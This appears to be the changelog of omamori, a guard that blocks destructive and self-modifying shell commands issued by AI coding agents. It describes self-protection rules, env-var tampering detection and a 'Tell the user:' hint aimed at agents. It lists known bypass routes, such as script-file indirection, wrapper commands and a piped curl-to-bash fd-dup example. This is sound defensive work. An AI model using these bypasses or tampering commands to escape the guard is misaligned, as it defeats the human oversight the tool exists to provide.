- **`omamori explain` uses dry-run hook check** — No longer creates staging files or audit entries as side effects of explain. ([#299](https://github.com/yottayoshida/omamori/issues/299))
- **`InputTooLarge` reclassified as non-materializable** — Moved from materializable to non-materializable (always blocked). The parser cannot reliably extract meaningful content from oversized inputs. ([#299](https://github.com/yottayoshida/omamori/issues/299))

### Known Limitations

- Staging directory does not verify permissions on existing directories (deferred to future release).
- `sync_all()` on staging files could be relaxed to `sync_data()` for better performance (deferred to future release).

## [0.11.1] - 2026-06-06

**Summary**: Add `omamori break-glass` — a time-limited, audited bypass for specific rules when false positives occur. Activation requires interactive human confirmation (AI agents are blocked by two independent gates: `guard_ai_config_modification()` and a DI-13 builtin rule). All bypass activations and passthroughs are HMAC audit-logged. DI-13 self-protection rules (7 `omamori-*` rules) are structurally excluded from bypass at both activation time and evaluation time.

### Added

- **`omamori break-glass --rule <id>` subcommand** — Activates a time-limited bypass for a specific rule. Default duration 1 hour, configurable from 5 minutes to 24 hours (`--duration 30m`, `--duration 8h`). Maximum 3 concurrent bypasses. Interactive confirmation prompt with no `--yes` flag to prevent AI activation. ([#247](https://github.com/yottayoshida/omamori/issues/247))
- **`omamori break-glass --status`** — Shows all active bypasses with remaining time. ([#247](https://github.com/yottayoshida/omamori/issues/247))
- **`omamori break-glass --clear [--rule <id>]`** — Revokes one or all active bypasses early. Audit-logged. ([#247](https://github.com/yottayoshida/omamori/issues/247))
- **Layer 1 + Layer 2 break-glass integration** — Both PATH shim (Layer 1) and PreToolUse hook (Layer 2) check `is_bypassed()` before blocking. Bypassed commands execute with full audit trail. In strict audit mode, audit failure blocks the command (fail-closed). ([#247](https://github.com/yottayoshida/omamori/issues/247))
- **`HookCheckResult::AllowByBreakGlass` variant** — Distinguishes break-glass allow from normal allow for audit purposes. Includes rule name and expiry time. ([#247](https://github.com/yottayoshida/omamori/issues/247))
- **DI-13 rule: `omamori-break-glass-block`** — Prevents AI agents from activating break-glass via Layer 2 hook detection. Combined with `guard_ai_config_modification()` for defense-in-depth. ([#247](https://github.com/yottayoshida/omamori/issues/247))
- **Break-glass hint in block messages** — When a command is blocked, stderr now includes a hint: `hint: false positive? run 'omamori break-glass --rule <id>' to bypass for 1h`. ([#247](https://github.com/yottayoshida/omamori/issues/247))
- **`omamori doctor` break-glass section** — Shows active bypasses with remaining time in health check output. ([#247](https://github.com/yottayoshida/omamori/issues/247))
- **`omamori status` break-glass display** — Shows `[warn]` with bypassed rule names and remaining time. ([#247](https://github.com/yottayoshida/omamori/issues/247))
- **State file: `~/.local/share/omamori/break-glass.json`** — JSON state file with version field, atomic writes (tmp+fsync+rename), 0o600 permissions, symlink rejection. Already protected by `PROTECTED_FILE_PATTERNS`. ([#247](https://github.com/yottayoshida/omamori/issues/247))
- **`is_bypassed()` fail-closed on all error paths** — No file, corrupted JSON, wrong version, symlink, expired entry, I/O error all return `false`. Non-bypassable rules checked at both activation and evaluation time. ([#247](https://github.com/yottayoshida/omamori/issues/247))
- **17 unit tests** — Covering no-file, corrupted JSON, wrong version, expired entry, active entry, non-bypassable rules, wrong rule, symlink rejection, duration parsing (valid/too-short/too-long/invalid), DI-13 denylist sync, and format_remaining display. ([#247](https://github.com/yottayoshida/omamori/issues/247))

## [0.11.0] - 2026-05-30

**Summary**: Add `omamori setup` — a single interactive command that replaces the 5-step manual onboarding flow (install → hooks → edit shell profile → source → doctor) with one guided wizard. The y/n prompt (default Y) appends a portable `$HOME/.omamori/shim` PATH entry to the user's shell profile. AI environments auto-skip the profile prompt. Includes `--dry-run` preview and `--non-interactive` mode for CI.

### Added

- **`omamori setup` subcommand** — Orchestrates `installer::install()` (shims + hooks), shell profile PATH append, and `integrity::full_check()` verification in a 3-step guided flow. Detects shell from `$SHELL` basename (zsh, bash only). Appends `export PATH="$HOME/.omamori/shim:$PATH"` with a versioned marker comment for idempotency. Exit codes: 0 (all done), 1 (preflight error or doctor failure), 2 (installed but profile skipped). ([#277](https://github.com/yottayoshida/omamori/issues/277))
- **`--dry-run` flag** — Shows what `setup` would do without creating or modifying any files. Correctly reflects AI environment detection (skips profile preview when AI env detected). ([#277](https://github.com/yottayoshida/omamori/issues/277))
- **`--non-interactive` flag** — Auto-appends PATH without prompting. Automatically enabled in AI environments (`CLAUDECODE`, `CODEX_CLI`, etc.). ([#277](https://github.com/yottayoshida/omamori/issues/277))
- **AI environment detection (DI-7)** — Reuses `doctor::is_ai_environment()` to skip profile modification when running inside AI agents. Install and hooks proceed normally (they strengthen protection). Manual PATH instructions printed instead. ([#277](https://github.com/yottayoshida/omamori/issues/277))
- **Broken symlink detection** — `handle_profile()` uses `fs::symlink_metadata()` to detect broken symlinks at the shell profile path before attempting any I/O, providing a clear error message instead of a confusing OS-level "No such file or directory". ([#277](https://github.com/yottayoshida/omamori/issues/277))
- **10 integration tests** — Covering non-interactive, idempotency, dry-run, AI env, unknown shell, already-configured, non-TTY stdin, bash profile selection, and unknown flag error paths. ([#277](https://github.com/yottayoshida/omamori/issues/277))

### Changed

- **`is_ai_environment()` visibility** — Changed from private to `pub(crate)` in `doctor.rs` so `setup.rs` can reuse it. No public API change. ([#277](https://github.com/yottayoshida/omamori/issues/277))
- **`layer2_tool_names()` respects `codex_config_outcome`** — No longer reports "Codex CLI" as installed when `codex_hooks = false` in the user's config (`ExplicitlyDisabled`). Previously only checked `codex_hooks_outcome`. ([#277](https://github.com/yottayoshida/omamori/issues/277))
- **Exit code reflects doctor verification** — `setup` returns exit 1 when `integrity::full_check()` finds failures, even if install and profile steps succeeded. Previously only checked profile status. ([#277](https://github.com/yottayoshida/omamori/issues/277))

## [0.10.14] - 2026-05-24

**Summary**: Categorize `omamori --help` output into ESSENTIALS / DIAGNOSTICS / CONFIGURATION sections and hide internal commands (`hook-check`, `cursor-hook`, `exec`) behind `--help-all`. Error messages now show a concise one-line hint instead of the full usage dump. Display-only change with no behavioral or routing modifications.

### Changed

- **`--help` output categorized** — 17 flat-listed subcommands reorganized into 3 sections (ESSENTIALS, DIAGNOSTICS, CONFIGURATION) with 11 user-facing commands visible. Internal commands hidden from default help. Reduces Hick's Law decision time ~61% (log2(17) → log2(3) first-stage). ([#281](https://github.com/yottayoshida/omamori/issues/281))
- **Error messages use concise hint** — All 15+ error-path format strings across 9 files replaced verbose full-usage dumps with `Run 'omamori --help' for usage.` (one-line `USAGE_HINT` constant). Matches git/cargo/rustup convention. `audit` subcommand errors similarly use `Run 'omamori audit' for usage.` instead of the full audit usage block. ([#281](https://github.com/yottayoshida/omamori/issues/281))

### Added

- **`--help-all` / `help-all` subcommand** — Shows all commands including INTERNAL section (`hook-check`, `cursor-hook`, `exec`) and the PATH shim paragraph. Additive match arm only — no existing routing modified. ([#281](https://github.com/yottayoshida/omamori/issues/281))
- **16 content assertion tests** — 11 tests in `src/util.rs` verifying category headers, internal command visibility, hint format, and help inventory coverage. 5 routing tests in `src/lib.rs` for `help`, `-h`, `--help-all`, `help-all`, `--version`. 6 tests in `src/cli/audit_cmd.rs` for audit error path hint format. ([#281](https://github.com/yottayoshida/omamori/issues/281))

## [0.10.13] - 2026-05-21

**Summary**: Extend `--json-error` structured JSON output from shell-command blocks to all deny paths — malformed input, missing fields, and protected file operations. AI agents now parse one JSON format regardless of block reason, eliminating fallback to exit-code-only detection for non-command blocks.

### Changed

- **`emit_json_error` signature: `command` → `hint`** — Callers now pass the hint string directly instead of having it derived internally from the command. This enables non-command deny paths (input validation, file protection) to provide context-appropriate hints. Existing shell-command call sites pass `format!("run \`omamori explain -- {command}\` for details")` preserving current behavior. ([#249](https://github.com/yottayoshida/omamori/issues/249))
- **`is_protected_file_path` return type: `Option<&str>` → `Option<(&str, &str)>`** — Returns `(pattern, reason)` tuple so `matched_pattern` can be populated in JSON output for file protection blocks. ([#249](https://github.com/yottayoshida/omamori/issues/249))
- **SECURITY.md schema documentation updated** — Scope expanded from "shell-command path only" to "all deny paths". New `layer2:input-validation` and `layer2:file-protection` layer values documented. Oracle minimization for input validation errors noted. ([#249](https://github.com/yottayoshida/omamori/issues/249))

### Added

- **`--json-error` for MalformedJson and MalformedMissingField** — Both emit identical JSON (`layer: "layer2:input-validation"`, `rule_id: "invalid-input"`) to minimize oracle exposure. Attackers cannot distinguish JSON parse failures from missing-field errors. Reason string is static (never includes raw stdin content). Early return pattern prevents verbose raw-input leakage. ([#249](https://github.com/yottayoshida/omamori/issues/249))
- **`--json-error` for FileOp protected file deny** — Both direct and unknown-tool paths emit `layer: "layer2:file-protection"`, `rule_id: "protected-file"` with `matched_pattern` populated from `PROTECTED_FILE_PATTERNS`. ([#249](https://github.com/yottayoshida/omamori/issues/249))
- **"Tell the user:" hint pattern** — New deny paths use a structured hint format directing AI agents to inform the user about the block and offer two choices: try a different approach or handle it directly. No bypass information provided. ([#249](https://github.com/yottayoshida/omamori/issues/249))
- **`HINT_INPUT_VALIDATION` and `HINT_FILE_PROTECTION` constants** — Module-level constants for hint strings, eliminating inline duplication across 4 call sites. ([#249](https://github.com/yottayoshida/omamori/issues/249))
- **8 new integration tests** — MalformedJson, MalformedMissingField, FileOp (direct + unknown-tool), single-object contract assertions, and verbose+json-error interaction tests confirming no raw-input leakage. ([#249](https://github.com/yottayoshida/omamori/issues/249))

## [0.10.12] - 2026-05-20

**Summary**: Replace verbose `omamori install` output (40+ lines of per-file paths and outcome variants) with a concise 4-line summary banner showing Layer 1 (shims), Layer 2 (hooks), Config, and Policy status at a glance. Users can now answer "am I protected?" in under one second.

### Changed

- **Install output replaced with summary banner** — `omamori install --hooks` now prints a 4-line status summary (`✓ Layer 1`, `✓ Layer 2`, `✓ Config`, `✓ Policy`) instead of listing every file path and merge outcome individually. Warnings (Codex CLI config disabled, Cursor manual merge needed) are collected and shown below the banner with `!` prefix and actionable remediation steps. Running without `--hooks` shows `- Layer 2: not requested (run with --hooks)`. ([#278](https://github.com/yottayoshida/omamori/issues/278))
- **Codex CLI false-OK prevention** — Layer 2 status now requires both `codex_hooks` and `codex_config` to be OK before classifying Codex CLI as "configured". Previously, hooks-only success could mask a user-disabled config (`codex_hooks = false`). ([#278](https://github.com/yottayoshida/omamori/issues/278))

### Added

- **`aggregate_layer2_status()` function** — Extracted Layer 2 tool classification into a testable function with 5 unit tests covering all-success, config-disabled-warn, all-none, mixed (Claude OK / Codex skipped), and Cursor-always-warns paths. ([#278](https://github.com/yottayoshida/omamori/issues/278))

## [0.10.11] - 2026-05-19

**Summary**: Document Codex CLI sandbox structural constraints in SECURITY.md and improve audit write failure warnings with `PermissionDenied` detection. Block decisions are completely unaffected (SEC-7 invariant preserved).

### Added

- **SECURITY.md: Codex CLI sandbox constraints section** — Documents two structural limitations when running under Codex CLI sandbox: PATH shim ineffectiveness (non-login shell) and audit write EPERM (restricted writable roots). Includes workaround guidance and cross-references. ([#271](https://github.com/yottayoshida/omamori/issues/271))

### Changed

- **Improved audit failure warnings for sandboxed environments** — When `logger.append()` fails with `PermissionDenied`, the warning now explains the sandbox context and provides actionable guidance (add audit log directory to writable paths) instead of a generic "failed to record" message. Non-permission errors retain the original message. Extracted `warn_audit_append_error` helper to centralize the branching logic. ([#271](https://github.com/yottayoshida/omamori/issues/271))

## [0.10.10] - 2026-05-18

**Summary**: Fix stash-then-exec stdout leak — `git stash push` informational output ("Saved working directory...") was leaking to the parent process stdout, violating omamori's output channel contract. Now captured and redirected to stderr (byte-preserving).

### Fixed

- **git stash stdout leak during stash-then-exec** — `SystemOps::git_stash()` used `.status()` which inherited stdout from the parent process. Switched to `.output()` with `.stdout(Stdio::piped())` and `.stderr(Stdio::inherit())`, then `write_all` captured stdout to stderr. The original command's stdout (e.g. `git reset --hard` output) is unaffected. ([#283](https://github.com/yottayoshida/omamori/issues/283))

## [0.10.9] - 2026-05-17

**Summary**: Context-aware evaluation is now enabled by default. New installs get smart regenerable-path downgrade (Tier 1) and git-aware evaluation (Tier 2) out of the box, eliminating first-day false positives on `rm -rf target/`, `rm -rf node_modules/`, etc. Existing users without a `[context]` section in their config are completely unaffected (`context` remains `None`). Users with `[context]` but no `[context.git]` will now get git-aware evaluation activated (safer direction — opt out by adding `[context.git]\nenabled = false`).

### Changed

- **`Config::default()` now includes `context: Some(ContextConfig::default())`** — previously `context: None`. First-time users (no config file) and `omamori init` users both get context-aware evaluation active from the start. ([#279](https://github.com/yottayoshida/omamori/issues/279))
- **`GitContextConfig` serde default for `enabled` field** — changed from `#[serde(default)]` (= `false`) to `#[serde(default = "default_git_enabled")]` (= `true`). When a config file has `[context.git]` without an explicit `enabled` key, git-aware evaluation is now on by default. ([#279](https://github.com/yottayoshida/omamori/issues/279))
- **`config_template()` output** — `[context]` section header is now uncommented so that `omamori init` creates a config file with context-aware evaluation active. Individual fields remain commented (serde defaults apply). ([#279](https://github.com/yottayoshida/omamori/issues/279))
- **`config.default.toml`** — `[context]` and `[context.git]` sections uncommented. `regenerable_paths` aligned with code defaults (added `.next/`, `.cache/`). ([#279](https://github.com/yottayoshida/omamori/issues/279))

### Added

- **`impl Default for ContextConfig`** — explicit default implementation with `default_regenerable_paths()`, `default_protected_paths()`, and `GitContextConfig::default()`.
- **4 new tests** — `default_config_has_context_enabled`, `config_default_toml_context_matches_defaults`, `config_template_roundtrip_has_context`, `serde_empty_git_section_defaults_enabled_true`.

## [0.10.8] - 2026-05-13

**Summary**: Fix misleading hook-check messages — `RuleConfig.message` is shared by both the shim path (which executes Trash/stash actions) and the hook-check path (which only blocks), so the old action-completed wording ("moved to Trash", "stashed changes") was false in the hook-check path. Replaced with neutral wording ("intercepted … targets not deleted", "intercepted … changes preserved") that is accurate in both paths.

### Fixed

- **Misleading hook-check messages** — The `rm-recursive-to-trash` and `git-reset-hard-stash` rules claimed actions were taken ("moved to Trash", "stashed changes before running") even when the hook-check path only blocked the command without executing any action. Replaced with neutral "intercepted" wording that is truthful in both the shim path (action executed) and hook-check path (block only). ([#274](https://github.com/yottayoshida/omamori/issues/274))

## [0.10.7] - 2026-05-13

**Summary**: Documentation accuracy, CI parity, and developer tooling improvements — no detection logic changes.

### Fixed

- **SECURITY.md fd-dup limitation accuracy** — Narrowed the `source /dev/fd/N N<&0` limitation entry: piped variants (e.g. `curl … | bash -c 'source /dev/fd/3' 3<&0`) ARE caught by pipe-to-shell detection; only standalone fd-dup invocations without a pipe context remain undetected. Empirically verified before doc edit. ([#262](https://github.com/yottayoshida/omamori/issues/262))
- **Human-facing terminology cleanup** — Renamed "string-level" to "token-level" / "phase-1b" in doc comments and verbose stderr output. JSON output (`layer2:meta-pattern`), audit log tags, and taxonomy constants are frozen for v0.11.0 backward compatibility. ([#263](https://github.com/yottayoshida/omamori/issues/263))
- **CI clippy parity** — Added `--all-targets --all-features` to CI clippy job, matching the local `pre-pr-check.sh` invocation. ([#264](https://github.com/yottayoshida/omamori/issues/264))
- **Lockfile script diagnostics** — Removed `2>/dev/null` from `cargo metadata` call in `check-lockfile-regressions.sh` so errors surface instead of being silently swallowed. ([#265](https://github.com/yottayoshida/omamori/issues/265))
- **Stale TODO hygiene** — Updated `TODO(v0.10.0)` refs to `v0.11.0` and historical version refs to "since v0.10.0" where they describe shipped features. ([#266](https://github.com/yottayoshida/omamori/issues/266))

### Added

- **Acceptance test headless compatibility** — Added "Headless / Codex compatibility" section to `ACCEPTANCE_TEST.md` classifying each row as full-headless, hook-check-alternative, or non-headless-required. `hook-check` is Layer 2 dry-run only and cannot replace Layer 1 shim, real session tamper protection, or real audit side effects. ([#257](https://github.com/yottayoshida/omamori/issues/257))

## [0.10.6] - 2026-05-12

**Summary**: Four bug fixes — CI format blocker, symlink-via-backup arbitrary file overwrite (security), flaky parallel test, and stale acceptance test version.

### Fixed

- **CI format blocker** — `cargo fmt --all` applied to `src/engine/shim.rs`, `src/installer.rs`, `src/integrity.rs` (10 hunks, whitespace-only). Unblocked CI for all subsequent PRs. ([#259](https://github.com/yottayoshida/omamori/issues/259))
- **Symlink-via-backup file overwrite (security)** — Replaced `fs::copy` with `atomic_write` for the backup path in `update_codex_config`. `fs::copy` followed symlinks, so a symlink at `config.toml.bak` could overwrite an arbitrary file. `atomic_write` uses temp file + `rename(2)`, which atomically replaces the symlink without following it. Zero `fs::copy` calls remain in the codebase. DREAD 5.2 (Medium). ([#258](https://github.com/yottayoshida/omamori/issues/258))
- **Flaky parallel test** — Added missing `#[serial_test::serial]` to `doctor_does_not_count_user_hook_as_duplicate`, which mutated HOME without serialization, causing intermittent failures in other HOME-dependent tests. ([#260](https://github.com/yottayoshida/omamori/issues/260))
- **Stale acceptance test version** — Updated `ACCEPTANCE_TEST.md` sanity check from `0.10.3` to `0.10.6`. ([#261](https://github.com/yottayoshida/omamori/issues/261))

## [0.10.5] - 2026-05-10

**Summary**: Fix stale hook entry accumulation in `~/.claude/settings.json` ([#254](https://github.com/yottayoshida/omamori/issues/254)). When the omamori install root changed (brew upgrade, `--base-dir`, CI temp dirs), `merge_claude_settings()` failed to detect old entries and accumulated duplicates. Now uses `x-omamori-version` tag (primary) + path-based fallback (secondary) to identify ALL omamori-managed entries regardless of origin root, removing stale entries via `retain()` before inserting one clean canonical entry. Also a security fix: stale entries pointing to predictable `/var/folders/` temp paths were exploitable (T3 DREAD 7.6).

### Fixed

- **Stale hook entry accumulation** — `merge_claude_settings()` replaced single-match `.position()` with `retain()` + union identification (`x-omamori-version` tag OR path prefix). N install invocations from any install root now produce exactly 1 omamori PreToolUse entry.
- **Hybrid entry surgical extraction** — when omamori hooks coexist with user hooks in a single entry, only the omamori inner hook is removed. The `x-omamori-version` tag is stripped after extraction so the remaining user-only entry is not misidentified on subsequent runs.
- **Shim stale detection** — `ensure_settings_current_for()` now detects multiple omamori entries and forces resync, with command path verification against the current install root.

### Added

- **`StaleEntriesCleaned(usize)` outcome** — install and shim report how many stale entries were cleaned.
- **Doctor duplicate detection** — `omamori doctor` warns when multiple omamori PreToolUse entries exist, with pattern-based fallback for untagged legacy entries.
- **New helpers**: `has_omamori_version_tag`, `is_omamori_entry_any_root`, `is_safe_to_remove`, `is_omamori_hook_path` (2-component suffix match).
- **11 new tests** covering cross-root cleanup, legacy entries, hybrid preservation, uninstall cleanup, shim resync, doctor detection, idempotency, P0 regression (tag strip), and 3 negative tests (over-deletion prevention).

## [0.10.4] - 2026-05-09

**Summary**: Remove all 25 Phase 1A meta-patterns (18 path-based + 7 verb-based) that caused 5-12 false-positive blocks per day on legitimate developer workflows. All protection is now provided by Phase 1B token-level detectors (env-var tampering, PATH override bypass), Phase 2 builtin rules (`omamori-*-block` for self-modification verbs), `PROTECTED_FILE_PATTERNS` (Edit/Write tool gate), and the Layer 1 PATH shim. Net change: ~750 lines deleted.

### Removed

- **`META_PATTERNS_PATH` (18 entries) + `META_PATTERNS_VERB` (7 entries)** — substring-matching arrays that powered Phase 1A detection. Bypassable via script file indirection ([#251](https://github.com/yottayoshida/omamori/issues/251)) and the primary source of false-positive blocks on `grep`, `git commit -m`, `gh issue create --body`, and similar commands that mention protected paths or verbs in data context.
- **`MetaPatternKind` enum**, **`WRITE_VERBS` const**, **`blocked_string_patterns()` fn** from `src/installer.rs`.
- **`strip_quoted_data()`**, **`env_dash_s_payload()`**, **`EXECUTION_WRAPPERS`**, **`is_verb_executable_position()`**, **`detect_verb_at_command_position()`**, **`matches_verb_pattern_at()`** from `src/engine/hook.rs` — data-context recognition and verb-position detection infrastructure that only served meta-pattern matching.
- **Property tests 1 & 2** (`prop_trigger_inside_quoted_body_arg_is_allowed`, `prop_trigger_in_raw_command_position_is_blocked`) and supporting generators (`VERB_PATTERNS_FOR_PROPTEST`, `DATA_FLAG_HOSTS`, `arb_verb_pattern`, `arb_data_flag_host`) from `src/property_tests.rs`. Property 3 (`prop_subshell_inner_verb_blocked`) retained — tests Phase 2 defense.
- **16 `HOOK_DECISION_CASES` entries** (categories 15a, 15c, 15c-iso, 15d) that tested meta-pattern-only detection paths.
- **7 CLI tests** that asserted meta-pattern blocking behavior.
- **`META_PATTERN_CATEGORY_FLOORS` const** and `corpus_includes_meta_pattern_coverage()` floor test.
- **Invariants #6f, #6g, #6h** from `scripts/check-invariants.sh` (meta-pattern floor tests).
- **Design invariants DI-9, DI-14, DI-15, DI-16** retired in `SECURITY.md` (all depended on meta-pattern or `strip_quoted_data` infrastructure).

### Changed

- **`check_pre_phase_2()` refactored**: removed all meta-pattern loops; now runs Phase 1B detectors (`detect_env_var_tampering`, `detect_path_shim_bypass`) then Phase 2 parse. `relaxed_by` infrastructure removed (`Allow` variant simplified, `audit_log_hook_allow_relaxed()` deleted, `PrePhase2Ok` reduced to `Vec<CommandInvocation>`).
- **7 `HOOK_DECISION_CASES` entries relabeled** from `meta-pattern-*` to `phase2-self-protect-*` — these commands are now caught by Phase 2 builtin rules instead of meta-patterns.
- **4 FP-relief test cases added** to `HOOK_DECISION_CASES`: `cat ~/.claude/settings.json`, `grep pattern ~/.claude/settings.json`, `git commit -m "codex_hooks discussion"`, `gh issue create --body "see .claude/settings.json"` — all now Allow.
- **V-014 audit test** trigger changed from `omamori uninstall` (was BlockMeta via meta-pattern) to `unset CLAUDECODE` (BlockMeta via Phase 1B).
- **DI-13** updated: Phase 2 builtin rules are now the primary (not defense-in-depth) Layer 2 defense for self-modification verbs.
- **SECURITY.md**: defense boundary matrix, hook coverage, bypass corpus, audit defense boundary, and known operational caveats sections updated to reflect meta-pattern removal. `blocked_command_patterns` references replaced with `PROTECTED_FILE_PATTERNS` where applicable.
- **ACCEPTANCE_TEST.md**: all meta-pattern route references updated to Phase 2 builtin rule / `PROTECTED_FILE_PATTERNS` equivalents.
- **README.md**: Layer 2 description updated; version reference bumped to v0.10.4.

### UX impact

- False-positive blocks on developer workflows: **5-12/day → 0/day**. Commands like `grep pattern ~/.claude/settings.json`, `git commit -m "fix config disable"`, and `gh issue create --body "see audit.jsonl"` no longer trigger false-positive blocks.
- Security block coverage: unchanged. All self-modification verbs, env-var tampering, PATH override bypass, pipe-to-shell, and file-path protection remain active via Phase 1B + Phase 2 + PROTECTED_FILE_PATTERNS.

## [0.10.3] - 2026-05-08

**Summary**: Self-block relief for AI workflows ([#240](https://github.com/yottayoshida/omamori/issues/240)). Verb-based meta-pattern detection moves from `command.contains` substring matching to token-level position-aware lattice (mirroring Phase 1B). Path-based 18 entries retain substring match for T3 defense. The data-context residual quote-strip backstop catches verbs invoked via wrapper grammars (`xargs`, `find -exec`, `env -S`, double-quoted `$(...)`, etc.) without re-introducing FP on quoted bodies. Self-modification verbs gain Phase 2 builtin rules (`omamori-*-block`) as defense-in-depth, with `subcommand` position constraint preventing false positives like `omamori exec -- echo disable config`. ACCEPTANCE_TEST.md doc inaccuracies fixed in [#239](https://github.com/yottayoshida/omamori/issues/239) (PR2).

### Added

- **`META_PATTERNS_VERB` (7 entries) + `META_PATTERNS_PATH` (18 entries)** split with `MetaPatternKind` enum (`VerbAtCommandPosition` / `ProtectedPathSubstring`). Legacy `blocked_string_patterns()` returns the concatenation for backward compat.
- **`detect_verb_at_command_position`** (Phase 1A token-level detector) + `matches_verb_pattern_at` (n-token match with end-of-segment flag scan) + `is_verb_executable_position` (segment head OR after execution wrapper, recursively for chained wrappers like `time nohup verb`).
- **`EXECUTION_WRAPPERS`**: `xargs`, `time`, `nohup`, `nice`, `timeout`, `env`, `sudo`, `doas`, `pkexec`, `command`, `exec`. Treated as transparent for self-protect verb detection.
- **`strip_quoted_data`** (data-context recognition primitive, DI-14): single-quote complete strip, double-quote passive strip with `$(...)` and backtick preservation (DI-15). Used by the residual quote-strip backstop.
- **`env_dash_s_payload`** (env -S payload extraction): basename match for path-qualified `/usr/bin/env`, recursive wrapper position so `sudo env -S 'verb'` is caught.
- **6 builtin rules to `default_rules()`** ([PR1a](https://github.com/yottayoshida/omamori/pull/241)): `omamori-config-modify-block`, `omamori-uninstall-block`, `omamori-init-force-block`, `omamori-override-block`, `omamori-doctor-fix-block`, `omamori-explain-block`. Each uses the new `RuleConfig.subcommand` field for position-exact matching. `core_rule_names()` expanded from 7 to 13.
- **`HookCheckResult` struct variant refactor** ([PR1b](https://github.com/yottayoshida/omamori/pull/242)): `matched_pattern: Option<&'static str>`, `matched_position: Option<Range<usize>>`, `relaxed_by: Option<&'static str>` fields enable structured acceptance test assertions instead of brittle stderr substring matching (#239 root cause).
- **`hook-check --json-error` flag** ([PR1b](https://github.com/yottayoshida/omamori/pull/242)): emits a single JSON object on stderr for blocked shell commands. Schema documented in `SECURITY.md`. AI agent integrations parse this for retry / approach-switch decisions.
- **`omamori audit show --relaxed` flag**: surfaces Allow events tagged `layer2:relaxed:<source>` so the data-context heuristic's coverage is forensically reviewable.
- **`audit_log_hook_allow_relaxed`**: tags Allow paths that the residual quote-strip backstop relied on (DI-16) so FP regression is detectable.
- **3 proptest properties** in `src/property_tests.rs`: `prop_trigger_inside_quoted_body_arg_is_allowed`, `prop_trigger_in_raw_command_position_is_blocked`, `prop_subshell_inner_verb_blocked`. New CI `proptest-deep` job runs at `PROPTEST_CASES=2048` (ubuntu-latest).
- **HOOK_DECISION_CASES additions**: 60+ table-driven cases (fp_data-context, fn_raw-position, fp_flag-after-separator, fn_wrapper, fn_xargs-flag, fn_env-dash-s, fn_find-parallel, fn_double-quote-subst, fn_path-qualified-env, out-of-scope-allow).
- **`tests/cli.rs` hook_check_json_error contract tests** (6 cases): path BlockMeta exact metadata, verb BlockMeta null position, Phase 1B null metadata, BlockRule shape, BlockStructural exact wrapper layer, single-object stderr guard.
- **DI-13 / DI-14 / DI-15 / DI-16** invariants in `scripts/check-invariants.sh` (name-managed, not number-collision-prone): `phase1a-relaxation-requires-phase2`, `data-context-recognition-via-strip`, `data-context-substitution-preserved`, `data-flag-allow-emits-audit-with-relaxed-tag`.
- **block message bypass hint** (text mode): block stderr now includes `bypass:` line suggesting `--body-file <path>` when the protected token is in a data-context argument.
- `usage_text()` documents `--json-error` flag.

### Fixed

- **#240 false positives in data context**: `gh issue create --body "config disable bug"`, `git commit -m "test omamori uninstall flow"`, `gh pr create --body "omamori init --force is dangerous"`, etc. now allow. The `feedback_omamori_self_block_workarounds.md` 11 known patterns are largely resolved by token-level verb detection + residual quote-strip backstop.

### UX impact

- AI agent stderr parse target lines (block path): 2-4 lines text → 1 line JSON in `--json-error` mode.
- AI agent retry count for issue body / commit message style commands: 3-5 retries → 0 (one-shot allow).
- Self-hosting workaround patterns for omamori own development: 11 documented patterns → ≤2 (only path-based mentions remain).
- Block message label count (text mode): 1 chunk → 5 with verbose (rule_id / matched / context / hint / bypass).
- ACCEPTANCE_TEST.md precision: S-1/S-2 stderr regex aligned to the actual prefix set emitted by the binary (`omamori (hook:|blocked|failed to move)` — Layer 2 hook + rule-message/sudo escalation + Trash-failure fail-close), so EPERM trash-failure messages match. Rep-3 jq form rewritten to `(keys | length == 7) and (has("by_rule") | not)` which works on jq 1.6/1.7 (the legacy `[..., ...] | all` form errored with `Cannot check whether array has a string key`). S-3' precondition is now explicit (raw terminal only — AI session is blocked by `omamori-config-modify-block`). D-1/D-2 require an installed-shim env, not isolated sandbox. New `AI-data-flag-*` rows pin #240 effect via `hook-check` dry-run (data-context ALLOW + inner-substitution BLOCK + audit `relaxed` tag emission). Acceptance preconditions now require local-installing the release-candidate binary + `omamori install --force` + Claude session restart, since AI-data-flag-* execution self-blocks under v0.10.2 hooks.

### Known limitations

- **`omamori break-glass` implemented in v0.11.1**: time-limited, audited bypass for false positives. See [0.11.1] entry above.
- **Path-based 18 entries retain substring match**: `gh issue create --body "see ~/.claude/settings.json"` is still BLOCKED by design (T3 heredoc redirect to protected path defense). Use `--body-file <path>` as a one-off bypass. A structural revision scoping path patterns to writeable surface only is planned for v0.11.x.
- **v0.10.2 → v0.10.3 incidental coverage narrow**: 5 vectors that v0.10.2's broad substring match incidentally caught are now allowed. All consistent with previously-declared scope-outs (non-default shells `tcsh`/`su`, interpreter family `awk`/`perl` per [#74](https://github.com/yottayoshida/omamori/issues/74), alias dynamic dispatch). Documented in `SECURITY.md` "Broad match by design" section.
- **`--json-error` JSON contract scope**: applies to the shell-command path only. Other deny paths (malformed hook input, file-op deny, unknown-tool fail-open) retain free-form stderr; extension is a follow-up.
- **`--json-error` mode skips audit emission**: the trade-off keeps stderr a single parseable JSON object even in degraded audit environments. Operators needing full audit coverage should not pass `--json-error`.
- **Word-boundary FP**: `echo omamori uninstaller` is still blocked by the residual backstop (uninstaller has `omamori uninstall` prefix). Pre-existing in v0.10.2, not introduced by v0.10.3.

### Notes on this release

This release delivers an immediate-relief fix for verb triggers in data context (covers ~11 known self-block patterns documented in `feedback_omamori_self_block_workarounds.md`).

The two-stage strategy is intentional: v0.10.3 = immediate verb relief + Phase 2 builtin defense-in-depth + audit forensic surface. v0.11.x = structural revision (path patterns scoped to writeable surface, `--break-glass` flag, `omamori init` onboarding, `--json-error` extension to non-block paths). The split keeps the v0.10.3 PR series merge-able in clean increments without scope creep.

PR series merged: [PR1a #241](https://github.com/yottayoshida/omamori/pull/241) (Phase 2 builtin rules), [PR1b #242](https://github.com/yottayoshida/omamori/pull/242) (Decision struct + `--json-error`), [PR1c #243](https://github.com/yottayoshida/omamori/pull/243) (token-level verb detection), PR1d (this, audit relaxed tag + invariants + UX), PR2 (#239 acceptance test doc fix).

## [0.10.2] - 2026-05-06

